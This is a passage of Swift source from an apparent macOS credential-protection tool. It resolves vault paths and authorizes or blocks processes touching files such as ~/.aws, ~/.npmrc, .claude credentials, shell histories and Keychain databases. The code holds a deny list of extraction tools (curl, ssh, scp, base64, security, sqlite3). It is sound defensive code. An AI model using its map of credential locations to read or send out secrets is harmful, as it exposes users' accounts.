    private static let broadForbiddenCanonicalRoots: Set<String> = [
        "/", "/System", "/Library", "/Users", "/Applications", "/Volumes",
        "/tmp", "/var", "/private", "/private/var", "/private/tmp", "/private/etc",
        "/etc", "/bin", "/usr", "/sbin", "/opt", "/cores", "/dev"
    ]

    /// Resolves a normalized vault path through filesystem symlinks (walking up at most 2 missing leaf components
    /// when e.g. `~/.s3cfg` does not exist yet inside a symlinked parent), returning `nil` if unchanged or if the
    /// symlink points to an overly broad OS/home root (CWE-41).
    public static func canonicalVaultTargetPath(
        forNormalizedPath normPath: String,
        homeDirectory: String
    ) -> String? {
        guard normPath.hasPrefix("/"), !normPath.utf8.contains(0) else { return nil }
        let normHome = normalizePath(homeDirectory, homeDirectory: homeDirectory)

        var probe = normPath
        var missingTail: [String] = []
        for _ in 0..<3 {
            if let resolvedPtr = Darwin.realpath(probe, nil) {
                defer { free(resolvedPtr) }
                guard var canon = String(validatingUTF8: resolvedPtr) else { return nil }
                for comp in missingTail.reversed() {
                    canon = (canon as NSString).appendingPathComponent(comp)
                }
                let normCanon = normalizePath(canon, homeDirectory: homeDirectory)
                guard !normCanon.isEmpty,
                      normCanon != normPath,
                      !broadForbiddenCanonicalRoots.contains(normCanon),
                      normCanon != normHome else {
                    return nil
                }
                if let resolvedHomePtr = Darwin.realpath(normHome, nil) {
                    defer { free(resolvedHomePtr) }
                    let canonHome = normalizePath(String(cString: resolvedHomePtr), homeDirectory: homeDirectory)
                    if normCanon == canonHome {
                        return nil
                    }
                }
                return normCanon
            }
            let last = (probe as NSString).lastPathComponent
            let parent = (probe as NSString).deletingLastPathComponent
            guard !last.isEmpty, last != "/", !parent.isEmpty, parent != probe else {
                break
            }
            missingTail.append(last)
            probe = parent
        }
        return nil
    }

    // Workspaces are canonicalized at registration. A replacement link must never move that boundary.
    static func watchTargets(for vault: ProtectedVault, normalizedPath: String, homeDirectory: String) -> [String] {
        guard !vault.isAgentWorkspace,
              let target = canonicalVaultTargetPath(forNormalizedPath: normalizedPath, homeDirectory: homeDirectory)
        else { return [normalizedPath] }
        return [normalizedPath, target]
    }

    /// Returns both the configured normalized vault prefixes AND any symlink-resolved canonical targets
    /// so accesses via real paths (and kernel `PROC_PIDFDVNODEPATHINFO` canonical vnode paths) match watched vaults.
    public static func effectiveVaultPrefixes(
        for vault: ProtectedVault,
        homeDirectory: String
    ) -> [String] {
        var result: [String] = []
        for resolved in vault.resolvedPaths(homeDirectory: homeDirectory) {
            let norm = normalizePath(resolved, homeDirectory: homeDirectory)
            guard !norm.isEmpty else { continue }
            for target in watchTargets(for: vault, normalizedPath: norm, homeDirectory: homeDirectory)
            where !result.contains(target) {
                result.append(target)
            }
        }
        return result
    }

    private static func matchesScopedSubvault(
        _ normPath: String,
        relativePaths: [String],
        homeDirectory: String
    ) -> Bool {
        for rel in relativePaths {
            let configured = normalizePath(
                rel.hasPrefix("~/") ? homeDirectory + String(rel.dropFirst(1)) : rel,
                homeDirectory: homeDirectory
            )
            if pathMatchesVaultPrefix(normPath, vaultPrefix: configured) {
                return true
            }
            if let canon = canonicalVaultTargetPath(forNormalizedPath: configured, homeDirectory: homeDirectory),
               pathMatchesVaultPrefix(normPath, vaultPrefix: canon) {
                return true
            }
        }
        return false
    }

    private static func cliMatchesScopedVaultTarget(
        processName: String,
        vaultID: String,
        touchedPath: String,
        homeDirectory: String
    ) -> Bool {
        let normPath = normalizePath(touchedPath, homeDirectory: homeDirectory)
        let canonical = canonicalVersionedCLIToolName(processName).lowercased()
        if vaultID == "shell.ssh" {
            if canonical == "gpgconf" {
                return ProcessInspector.isSSHAgentSocketPath(normPath, homeDirectory: homeDirectory)
            }
            return true
        }
        if vaultID == "shell.aws" {
            switch canonical {
            case "aws", "sam":
                return normPath.contains("/.aws")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.aws"], homeDirectory: homeDirectory)
            case "terraform":
                return normPath.contains("/.terraform")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.terraform.d/credentials.tfrc.json"], homeDirectory: homeDirectory)
            case "s3cmd":
                return normPath.contains("/.s3cfg")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.s3cfg"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        if vaultID == "shell.cloudkube" {
            switch canonical {
            case "kubectl", "helm", "k9s":
                return normPath.contains("/.kube")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.kube"], homeDirectory: homeDirectory)
            case "gcloud", "gsutil", "bq":
                return normPath.contains("/.config/gcloud")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.config/gcloud"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        if vaultID == "shell.tokens" {
            switch canonical {
            case "npm", "pnpm", "yarn", "bun":
                return normPath.hasSuffix("/.npmrc")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.npmrc"], homeDirectory: homeDirectory)
            case "twine", "uv":
                return normPath.hasSuffix("/.pypirc")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.pypirc"], homeDirectory: homeDirectory)
            case "git", "git-remote-https", "git-remote-http", "git-credential-osxkeychain":
                return normPath.hasSuffix("/.git-credentials")
                    || normPath.hasSuffix("/.netrc")
                    || normPath.hasPrefix("Git credential helper")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.git-credentials", "~/.netrc"], homeDirectory: homeDirectory)
            case "docker", "docker-buildx", "docker-compose", "docker-credential-desktop", "docker-credential-osxkeychain":
                return normPath.contains("/.docker/")
                    || normPath.hasSuffix("/.docker/config.json")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.docker/config.json"], homeDirectory: homeDirectory)
            case "gh":
                return normPath.contains("/.config/gh/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.config/gh/hosts.yml"], homeDirectory: homeDirectory)
            case "cargo":
                return normPath.contains("/.cargo/credentials")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.cargo/credentials.toml", "~/.cargo/credentials"], homeDirectory: homeDirectory)
            case "gem", "bundle":
                return normPath.contains("/.gem/credentials")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.gem/credentials"], homeDirectory: homeDirectory)
            case "composer":
                return normPath.contains("/.composer/auth.json")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.composer/auth.json"], homeDirectory: homeDirectory)
            case "psql", "pg_dump", "pg_restore":
                return normPath.hasSuffix("/.pgpass")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.pgpass"], homeDirectory: homeDirectory)
            case "mysql", "mysqldump":
                return normPath.hasSuffix("/.my.cnf")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.my.cnf"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        if vaultID == "shell.ai_agents" {
            switch canonical {
            case "claude":
                return normPath.contains("/.claude/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.claude/.credentials.json"], homeDirectory: homeDirectory)
            case "codex":
                return normPath.contains("/.codex/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.codex/auth.json"], homeDirectory: homeDirectory)
            case "huggingface-cli", "hf":
                return normPath.contains("/huggingface/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.cache/huggingface/token"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        if vaultID == "shell.cloud_clis" {
            switch canonical {
            case "op":
                return normPath.contains("/.config/op")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.config/op"], homeDirectory: homeDirectory)
            case "fly", "flyctl":
                return normPath.contains("/.fly/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.fly/config.yml"], homeDirectory: homeDirectory)
            case "pulumi":
                return normPath.contains("/.pulumi/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.pulumi/credentials.json"], homeDirectory: homeDirectory)
            case "stripe":
                return normPath.contains("/.config/stripe")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.config/stripe"], homeDirectory: homeDirectory)
            case "supabase":
                return normPath.contains("/.config/supabase")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.config/supabase"], homeDirectory: homeDirectory)
            case "vercel":
                return normPath.contains("/com.vercel.cli/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/Library/Application Support/com.vercel.cli/auth.json"], homeDirectory: homeDirectory)
            case "wrangler":
                return normPath.contains("/.wrangler/")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/Library/Preferences/.wrangler/config/default.toml"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        if vaultID == "shell.history" {
            switch canonical {
            case "zsh":
                return normPath.hasSuffix("/.zsh_history")
                    || normPath.contains("/.zsh_sessions")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.zsh_history", "~/.zsh_sessions"], homeDirectory: homeDirectory)
            case "bash", "sh":
                return normPath.hasSuffix("/.bash_history")
                    || normPath.contains("/.bash_sessions")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.bash_history", "~/.bash_sessions"], homeDirectory: homeDirectory)
            case "fish":
                return normPath.hasSuffix("/fish_history")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.local/share/fish/fish_history"], homeDirectory: homeDirectory)
            case "psql":
                return normPath.hasSuffix("/.psql_history")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.psql_history"], homeDirectory: homeDirectory)
            case "mysql":
                return normPath.hasSuffix("/.mysql_history")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.mysql_history"], homeDirectory: homeDirectory)
            case "node":
                return normPath.hasSuffix("/.node_repl_history")
                    || matchesScopedSubvault(normPath, relativePaths: ["~/.node_repl_history"], homeDirectory: homeDirectory)
            default:
                return false
            }
        }
        return true
    }

    /// Authorizes `node` on `~/.node_repl_history` strictly when running as an interactive bare REPL attached to a verified TTY.
    private static func isInteractiveNodeREPLHistoryOwner(_ actor: ProcessInfoRecord) -> Bool {
        guard actor.pid > 1,
              actor.arguments.count == 1,
              actor.supplyChainManager == nil,
              !actor.hasInjectionOrDebugAbuse,
              ProcessInterceptor.hasTrustedTerminalHost(pid: actor.pid),
              ProcessInterceptor.hasInteractiveTerminal(pid: actor.pid) else {
            return false
        }
        return true
    }

    static let shellHistoryInteractiveShellNames: Set<String> = ["zsh", "bash", "sh", "fish"]

    /// Authorizes `zsh`/`bash`/`sh` on `shell.history` ONLY when running as an interactive user shell session
    /// (never for `-c` one-liners, `-s` stdin streams, piped stdin, or shell script files).
    static func isInteractiveHistoryShellOwner(_ actor: ProcessInfoRecord) -> Bool {
        guard ProcessInterceptor.isKnownLoginShellPath(actor.executablePath),
              ProcessInterceptor.hasVerifiedShellBinaryIdentity(
                  pid: actor.pid,
                  executablePath: actor.executablePath,
                  codeSignature: actor.codeSignature
              ),
              ProcessInterceptor.hasInteractiveShellArguments(actor.arguments),
              actor.supplyChainManager == nil,
              !actor.hasInjectionOrDebugAbuse else {
            return false
        }

        guard ProcessInterceptor.hasTrustedTerminalOrAttachedMultiplexerHost(pid: actor.pid) else { return false }
        if ProcessInterceptor.hasInteractiveTerminal(pid: actor.pid) { return true }
        // Terminal can close a login shell's stdin before its final history flush.
        return actor.arguments.first?.hasPrefix("-") == true
            && !ProcessInterceptor.hasOpenStdinDescriptor(pid: actor.pid)
    }

    public static func resolveEffectiveMode(
        globalMode: VaultProtectionMode,
        vaultMode: VaultProtectionMode
    ) -> VaultProtectionMode {
        if globalMode == .disabled || vaultMode == .disabled {
            return .disabled
        }
        if globalMode == .watchOnly || vaultMode == .watchOnly {
            return .watchOnly
        }
        if globalMode == .strictStop || vaultMode == .strictStop {
            return .strictStop
        }
        return .armedHold
    }

    private static func unauthorizedVerdict(for mode: VaultProtectionMode) -> AccessVerdict {
        switch mode {
        case .armedHold: return .held
        case .strictStop: return .stopped
        case .watchOnly: return .watched
        case .disabled: return .allowed
        }
    }

    static let dataVolumeRoot = "/System/Volumes/Data"
    static let localSnapshotsRoot = "/Volumes/com.apple.TimeMachine.localsnapshots"

    // Match the data-side spelling of macOS firmlinks without resolving a live file
    // (a snapshot may contain credentials that no longer exist on the live volume).
    private static func vaultVolumePath(_ path: String) -> String {
        var result = path
        if result.hasPrefix(dataVolumeRoot + "/") {
            result = String(result.dropFirst(dataVolumeRoot.count))
        }
        guard result.hasPrefix(localSnapshotsRoot + "/") else { return result }
        let components = result.dropFirst(localSnapshotsRoot.count + 1).split(separator: "/")
        // Backups.backupdb/<machine>/<date>/<volume>/... also supports renamed volumes.
        let volumeIndex: Int
        if components.first == "Backups.backupdb", components.count > 4 {
            volumeIndex = 3
        } else if let index = components.firstIndex(where: { $0 == "Data" || $0.hasSuffix(" - Data") }) {
            volumeIndex = index
        } else {
            return result
        }
        let relative = components.dropFirst(volumeIndex + 1)
        guard !relative.isEmpty, !relative.contains("..") else { return result }
        return "/" + relative.joined(separator: "/")
    }

    public static func normalizePath(_ rawPath: String, homeDirectory: String) -> String {
        var path = rawPath.trimmingCharacters(in: .whitespacesAndNewlines)
        if path == "~" {
            path = homeDirectory
        } else if path.hasPrefix("~/") {
            path = homeDirectory + String(path.dropFirst(1))
        }
        if path.hasPrefix("/System/Volumes/") || path.hasPrefix("/Volumes/") {
            path = vaultVolumePath(path)
        }
        if path.hasPrefix("/private/var/") {
            path = "/var/" + String(path.dropFirst("/private/var/".count))
        } else if path.hasPrefix("/private/tmp/") {
            path = "/tmp/" + String(path.dropFirst("/private/tmp/".count))
        } else if path == "/private/tmp" {
            path = "/tmp"
        }
        while path.count > 1 && path.hasSuffix("/") {
            path.removeLast()
        }
        return path
    }

    private static func isAppleSafariCryptexOrFrameworkBinary(_ execPath: String) -> Bool {
        let trustedPrefixes = [
            "/System/Volumes/Preboot/Cryptexes/App/",
            "/System/Cryptexes/App/",
            "/System/Library/PrivateFrameworks/Safari",
            "/System/Volumes/Preboot/Cryptexes/OS/System/Library/PrivateFrameworks/Safari"
        ]
        return trustedPrefixes.contains { execPath.hasPrefix($0) }
    }

    private static let allowedSafariWebKitXPCBundleIDs: Set<String> = [
        "com.apple.WebKit.Networking",
        "com.apple.WebKit.WebContent",
        "com.apple.WebKit.WebContent.CaptivePortal",
        "com.apple.WebKit.WebContent.Development",
        "com.apple.WebKit.GPU",
        "com.apple.WebKit.Databases",
        "com.apple.WebKit.PushAndBackground"
    ]

    private static func isVerifiedAppleSafariWebKitService(_ actor: ProcessInfoRecord) -> Bool {
        let sig = actor.codeSignature
        guard sig.isSigned, sig.isValid, sig.isApplePlatformBinary, !sig.isAdHoc,
              !actor.hasInjectionOrDebugAbuse, actor.supplyChainManager == nil,
              let bundleID = sig.bundleID,
              allowedSafariWebKitXPCBundleIDs.contains(bundleID) else {
            return false
        }
        let path = actor.executablePath
        let sealedWebKitRoots = [
            "/System/Library/Frameworks/WebKit.framework/",
            "/System/Volumes/Preboot/Cryptexes/App/System/Library/Frameworks/WebKit.framework/",
            "/System/Cryptexes/App/System/Library/Frameworks/WebKit.framework/",
            "/System/Volumes/Preboot/Cryptexes/OS/System/Library/Frameworks/WebKit.framework/"
        ]
        guard sealedWebKitRoots.contains(where: { path.hasPrefix($0) }),
              path.contains("/XPCServices/"),
              path.contains(".xpc/Contents/MacOS/") else {
            return false
        }

        func isSafariAncestor(_ anc: AncestorProcess) -> Bool {
            let p = anc.executablePath
            if p.hasPrefix("/Applications/Safari.app/")
                || p.hasPrefix("/System/Volumes/Preboot/Cryptexes/App/System/Applications/Safari.app/")
                || p.hasPrefix("/System/Cryptexes/App/System/Applications/Safari.app/")
                || isAppleSafariCryptexOrFrameworkBinary(p) {
                return true
            }
            if let bid = anc.bundleID,
               (bid == "com.apple.Safari" || bid.hasPrefix("com.apple.Safari.")) {
                return p.hasPrefix("/System/") || p.hasPrefix("/Applications/Safari.app/")
            }
            return false
        }

        if actor.ppid == 1 {
            // `launchd`-spawned XPC service: ensure no non-Safari intermediate ancestor was recorded
            return actor.ancestry.allSatisfy { $0.pid <= 1 || isSafariAncestor($0) }
        }
        // Direct child (`ppid > 1`): must descend from a verified Apple Safari host (never a shell, script, or third-party app)
        return !actor.ancestry.isEmpty && actor.ancestry.contains(where: isSafariAncestor)
    }

    private static let verifiedKeychainAppVendorTeamIDs: Set<String> = {
        var teams = Set<String>()
        for vault in VaultCatalog.defaultVaults() {
            teams.formUnion(vault.ownerMatcher.allowedTeamIDs)
        }
        for cliTeams in verifiedCLIVendorTeamsByExecutable.values {
            teams.formUnion(cliTeams)
        }
        // Additional verified Apple App Store & major macOS desktop vendors whose native apps call Security.framework
        teams.formUnion([
            "59GAB85EFG", // Apple Inc. (Xcode.app — App Store / Developer distribution)
            "JCRTNEU7GK", // Apple Inc. (Pages / Numbers / Keynote App Store distribution)
            "74K56878JF", // ThieftBlock
            "Z72PRUAWF6", // Secretive
            "J6S6Q257EK", // ProtonVPN AG
            "HKE973VLUW", // Duck Duck Go, Inc. (DuckDuckGo Browser)
            "57T9237FN3", // WhatsApp Inc.
            "L82V4Y2P3C", // WireGuard
            "VBG97UB4TA", // Objective-See Foundation (LuLu / BlockBlock)
            "BQR82RBBHL", // Slack Technologies / Salesforce
            "BJ4HAAB9B3", // Zoom Video Communications
            "2ZEFAR8TH3", // JetBrains s.r.o.
            "G7HH3F8CAK", // Dropbox, Inc.
            "2FNC3A47ZF", // Spotify
            "H7V7XYVQ7D"  // iTerm2
        ])
        return teams
    }()

    /// Authorizes genuine vendor-verified macOS `.app` bundles installed in `/Applications/` or `/System/Applications/`
    /// (e.g. Microsoft OneDrive, Chrome, Firefox, 1Password, Proton Pass, Slack, VS Code) accessing their own Keychain items
    /// via Apple's `Security.framework` (`~/Library/Keychains/.fl*` & `login.keychain-db`), while NEVER authorizing:
    /// - unknown/unapproved third-party Developer ID binaries dropped into `/Applications` (CWE-863),
    /// - embedded developer toolchains, compilers, or debuggers (`.app/Contents/Developer/`, `lldb`, `swift-frontend`, `git`),
    /// - CLI extractors (`/usr/bin/security`), script interpreters (`Python.app`, `Ruby.app`), or processes naming Keychain files in `argv`.
    private static func isVerifiedInstalledMacAppKeychainClient(_ actor: ProcessInfoRecord) -> Bool {
        guard actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              !actor.codeSignature.isAdHoc,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil,
              let bundleID = actor.codeSignature.bundleID,
              !bundleID.isEmpty else {
            return false
        }

        let isTrustedVendorOrApple: Bool = {
            if actor.codeSignature.isApplePlatformBinary {
                return true
            }
            guard let team = actor.codeSignature.teamID, !team.isEmpty else {
                return false
            }
            return verifiedKeychainAppVendorTeamIDs.contains(team)
        }()
        guard isTrustedVendorOrApple else {
            return false
        }

        let path = actor.executablePath
        let isSystemInstalledApp = path.hasPrefix("/Applications/")
            || path.hasPrefix("/System/Applications/")
            || path.hasPrefix("/Library/Application Support/")
        let isBundleExecutable = path.contains(".app/Contents/MacOS/")
            || path.contains(".xpc/Contents/MacOS/")
            || path.contains(".appex/Contents/MacOS/")
        let forbiddenBundleSubpaths = [
            "/Contents/Resources/",
            "/Contents/Developer/",
            "/Contents/SharedSupport/",
            "/Contents/usr/",
            "/Contents/bin/"
        ]
        guard isSystemInstalledApp,
              isBundleExecutable,
              !forbiddenBundleSubpaths.contains(where: { path.contains($0) }) else {
            return false
        }

        // Security.framework opens Keychain databases implicitly in-process; any binary taking a Keychain path in argv is performing raw file/CLI access.
        if actor.arguments.dropFirst().contains(where: { $0.lowercased().contains("keychain") }) {
            return false
        }

        let lowerPath = path.lowercased()
        let interpreterAppMarkers = ["/python.app/", "/ruby.app/", "/perl.app/", "/node.app/"]
        if interpreterAppMarkers.contains(where: { lowerPath.contains($0) }) {
            return false
        }

        // Exclude multi-tenant third-party extension/plugin runner hosts (`Code Helper (Plugin)`, `Cursor Helper (Plugin)`,
        // `Windsurf Helper (Plugin)`, `Antigravity IDE Helper (Plugin)`) where untrusted marketplace extensions run in-process (`CWE-863`).
        let lowerBundleID = bundleID.lowercased()
        if lowerPath.contains("helper (plugin)")
            || actor.processName.lowercased().contains("helper (plugin)")
            || lowerBundleID.hasSuffix(".helper.plugin")
            || lowerBundleID.contains(".extension-host")
            || lowerBundleID.contains(".plugin-host") {
            return false
        }

        if isForbiddenEmbeddedCLIExtractor(actor) {
            return false
        }

        return true
    }

    private static let forbiddenEmbeddedCLIExtractorSet: Set<String> = [
        "security", "osascript", "python", "python3", "node", "ruby", "perl",
        "curl", "sh", "bash", "zsh", "fish", "cat", "cp", "mv", "dd", "rsync",
        "scp", "sftp", "ssh", "git", "sqlite3", "tar", "zip", "ditto", "base64",
        "openssl", "xxd", "hexdump", "strings", "awk", "sed", "grep", "rg", "find",
        "lldb", "lldb-rpc-server", "lldb-mcp", "swift", "swiftc", "swift-frontend", "clang", "clang++",
        "bun", "deno", "java", "php", "pwsh"
    ]

    /// Checks `forbiddenEmbeddedCLIExtractorSet` against `processName`, executable basename, AND signed Mach-O
    /// `kSecCodeInfoIdentifier` (`bundleID` and its last dot-component) so renaming e.g. signed `python3`, `sqlite3`,
    /// `lldb`, or `security` inside a `.app/Contents/MacOS/` wrapper cannot evade detection (`CWE-863`).
    private static func isForbiddenEmbeddedCLIExtractor(_ actor: ProcessInfoRecord) -> Bool {
        if forbiddenEmbeddedCLIExtractorSet.contains(actor.processName.lowercased()) {
            return true
        }
        let execBase = ProcessInspector.fastLastPathComponent(actor.executablePath).lowercased()
        if forbiddenEmbeddedCLIExtractorSet.contains(execBase) {
            return true
        }
        if let sigID = actor.codeSignature.bundleID?.lowercased(), !sigID.isEmpty {
            if forbiddenEmbeddedCLIExtractorSet.contains(sigID) {
                return true
            }
            if let tail = sigID.split(separator: ".").last.map(String.init),
               forbiddenEmbeddedCLIExtractorSet.contains(tail) {
                return true
            }
        }
        return false
    }

    // Only recognized Chromium rendering cache entries at a profile root are
    // low-risk. A directory name elsewhere in the vault is not sufficient.
    private static func isRenderingCacheEntry(_ relative: String) -> Bool {
        guard relative.contains("Cache/") else { return false }
        let parts = relative.dropFirst().split(separator: "/", omittingEmptySubsequences: false)
        guard parts.count >= 2 else { return false }
        switch parts[parts.count - 2] {
        case "GPUCache", "GraphiteDawnCache", "DawnGraphiteCache", "DawnWebGPUCache",
             "DawnCache", "ShaderCache", "GrShaderCache": break
        default: return false
        }
        let root = parts.dropLast(2)
        guard root.isEmpty || root.elementsEqual(["Partitions", "app"]) ||
              (root.count == 1 && (parts[0] == "Default" || parts[0] == "Guest Profile" ||
                parts[0].wholeMatch(of: #/Profile [0-9]+/#) != nil)) else { return false }
        return parts.last?.wholeMatch(of: #/index|data_[0-3]|f_[a-fA-F0-9]{6}/#) != nil
    }

    private static let messagesCacheSegments: [String] = [
        "/NickNameCache/",
        "/CollaborationNoticeCache/"
    ]

    private static let safariCacheSegments: [String] = [
        "/Favicon Cache/",
        "/Touch Icons Cache/",
        "/Metadata Cache/"
    ]

    /// Only match vault-relative cache entries. Offline pages, HTTP responses,
    /// crash reports and code caches always pass through the normal owner policy.
    static func isNonSecretRuntimeCacheSubpath(_ relativeSubpath: String, vaultID: String?) -> Bool {
        guard relativeSubpath.hasPrefix("/"), relativeSubpath.count > 1 else {
            return false
        }
        if isRenderingCacheEntry(relativeSubpath) {
            return true
        }
        if (vaultID == nil || vaultID == "system.messages"),
           matchesCacheSegments(relativeSubpath, segments: messagesCacheSegments) {
            return true
        }
        if (vaultID == nil || vaultID == "browser.safari"),
           matchesCacheSegments(relativeSubpath, segments: safariCacheSegments) {
            return true
        }
        return false
    }

    private static func matchesCacheSegments(_ subpath: String, segments: [String]) -> Bool {
        for seg in segments {
            if subpath.contains(seg) || subpath.hasSuffix(String(seg.dropLast())) {
                return true
            }
        }
        return false
    }

    public static func isNonSecretRuntimeCachePath(_ normalizedPath: String) -> Bool {
        isNonSecretRuntimeCacheSubpath(normalizedPath, vaultID: nil)
    }

    private static let gitCallerPaths: Set<String> = {
        var paths: Set<String> = ["/usr/bin/git"]
        for root in ["/Library/Developer/CommandLineTools/usr", "/Applications/Xcode.app/Contents/Developer/usr"] {
            paths.insert(root + "/bin/git")
            for tool in ["git", "git-remote-http", "git-remote-https"] {
                paths.insert(root + "/libexec/git-core/" + tool)
            }
        }
        return paths
    }()

    /// Verifies launchd-spawned (`ppid == 1`) Apple Signed System Volume background indexers/scanners
    /// (`mdworker_shared`, `mdworker`, `mds`, `mds_stores`, `corespotlightd`, `backupd`, `syspolicyd`)
    /// and `cfprefsd` managing `Library/Preferences` / `.plist` files inside sandboxed app & group containers.
    private static func isVerifiedMacOSSystemFileDaemon(_ actor: ProcessInfoRecord, touchedPath: String) -> Bool {
        guard actor.ppid == 1,
              actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              actor.codeSignature.isApplePlatformBinary,
              !actor.codeSignature.isAdHoc,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil else {
            return false
        }

        let bundleID = actor.codeSignature.bundleID ?? ""

        // macOS `NSUserDefaults` preference daemon (`/usr/sbin/cfprefsd`) managing container preference domains
        if actor.executablePath == "/usr/sbin/cfprefsd",
           bundleID.hasPrefix("com.apple.cfprefsd"),
           (touchedPath.contains("/Library/Preferences") || touchedPath.hasSuffix(".plist")) {
            return true
        }

        let allowedSystemDaemons: [(execPrefix: String, bundlePrefix: String)] = [
            ("/System/Library/Frameworks/CoreServices.framework/Versions/A/Frameworks/Metadata.framework/Versions/A/Support/mdworker", "com.apple.mdworker"),
            ("/System/Library/Frameworks/CoreServices.framework/Versions/A/Frameworks/Metadata.framework/Versions/A/Support/mds", "com.apple.mds"),
            ("/System/Library/Frameworks/CoreServices.framework/Versions/A/Frameworks/CoreSpotlight.framework/", "com.apple.corespotlightd"),
            ("/System/Library/CoreServices/backupd.bundle/", "com.apple.backupd"),
            ("/usr/libexec/syspolicyd", "com.apple.syspolicyd")
        ]

        return allowedSystemDaemons.contains { rule in
            actor.executablePath.hasPrefix(rule.execPrefix) && bundleID.hasPrefix(rule.bundlePrefix)
        }
    }

    /// Verifies Apple Signed System Volume desktop file browsers, previewers, and sync daemons (`Finder`, `QuickLook*`,
    /// `DesktopServicesHelper`, `iconservicesagent`, `fileproviderd`, `bird`, `revisiond`) strictly for `.agentWorkspace` folders.
    /// Never authorizes shells, interpreters, compilers, editors, or user-invocable CLI utilities (`/bin/*`, `/usr/bin/*`).
    private static func isVerifiedAppleWorkspaceDesktopService(_ actor: ProcessInfoRecord) -> Bool {
        guard actor.codeSignature.isSigned,
              actor.codeSignature.isValid,
              actor.codeSignature.isApplePlatformBinary,
              !actor.codeSignature.isAdHoc,
              !actor.hasInjectionOrDebugAbuse,
              actor.supplyChainManager == nil,
              let bundleID = actor.codeSignature.bundleID,
              bundleID.hasPrefix("com.apple.") else {
            return false
        }

        let allowedPrefixes = [
            "/System/Library/CoreServices/Finder.app/",
            "/System/Library/Frameworks/QuickLook",
            "/System/Library/PrivateFrameworks/QuickLook",
            "/System/Library/PrivateFrameworks/DesktopServicesPriv.framework/",
            "/System/Library/CoreServices/iconservicesagent",
            "/System/Library/Frameworks/FileProvider.framework/",
            "/System/Library/PrivateFrameworks/CloudDocsDaemon.framework/",
            "/System/Library/PrivateFrameworks/GenerationalStorage.framework/"
        ]
        return allowedPrefixes.contains { actor.executablePath.hasPrefix($0) }
    }

    // A filename alone never establishes ownership. Limit this exception to the
    // observed names in the current user's Keychains directory, excluding subfolders.
    static func keychainMaintenanceKind(_ name: String) -> String? {
        if name.utf8.count == 11, name.hasPrefix(".fl"),
           name.dropFirst(3).allSatisfy({ $0.isASCII && $0.isHexDigit }) {
            return "lock_candidate"
        }
        let prefix = "login.keychain-db.sb-"
        guard name.utf8.count == prefix.utf8.count + 15, name.hasPrefix(prefix) else { return nil }
        let suffix = name.dropFirst(prefix.count)
        guard suffix.prefix(8).allSatisfy({ $0.isASCII && $0.isHexDigit }),
              suffix.dropFirst(8).first == "-",
              suffix.suffix(6).allSatisfy({ $0.isASCII && ($0.isLetter || $0.isNumber) }) else { return nil }
        return "temporary_candidate"
    }

    private static let xProtectDiscreteCredentialFileExtensions: Set<String> = [
        "sqlite", "sqlite3", "db", "wal", "shm", "json",
        "keychain", "keychain-db", "binarycookies",
        "pem", "key", "p12", "pfx", "dmp"
    ]

    private static let xProtectDiscreteCredentialFileNames: Set<String> = [
        "login data", "web data", "logins.json", "key4.db", "key3.db", "cert9.db"
    ]

    /// Authorizes read-only directory traversal (`O_RDONLY` on `S_IFDIR`, verified by `FileAccessMonitor`) performed by
    /// Apple's SIP-protected `XProtectRemediator*` malware/adware plugins inside built-in `~/Library/` application vaults.
    /// Regular file opens (`open file observed`), shell/SSH keys, canaries, workspaces, custom vaults, direct invocations
    /// outside `XProtectPluginService`, and non-UUID CLI arguments remain strictly subject to vault holds.
    private static func isXProtectDirectoryInspection(
        _ actor: ProcessInfoRecord,
        vault: ProtectedVault,
        path: String,
        home: String
    ) -> Bool {
        guard vault.permitsSystemMetadataIndexing,
              vault.id != "pm.thieftblock",
              (vault.category == .browser
                || vault.category == .mailClient
                || vault.category == .passwordManager
                || (vault.category == .custom && vault.allowsSystemMetadataIndexing == true)) else {
            return false
        }

        let root = "/Library/Apple/System/Library/CoreServices/XProtect.app/Contents/"
        let execPrefix = root + "MacOS/XProtectRemediator"
        let sig = actor.codeSignature
        guard actor.executablePath.hasPrefix(execPrefix) else { return false }
        let pluginName = String(actor.executablePath.dropFirst(execPrefix.count))
        guard !pluginName.isEmpty,
              pluginName.allSatisfy({ $0.isASCII && ($0.isLetter || $0.isNumber) }),
              actor.processName == "XProtectRemediator" + pluginName,
              sig.isSigned, sig.isValid, sig.isApplePlatformBinary, !sig.isAdHoc,
              sig.bundleID == "com.apple.XProtectFramework.plugins." + pluginName,
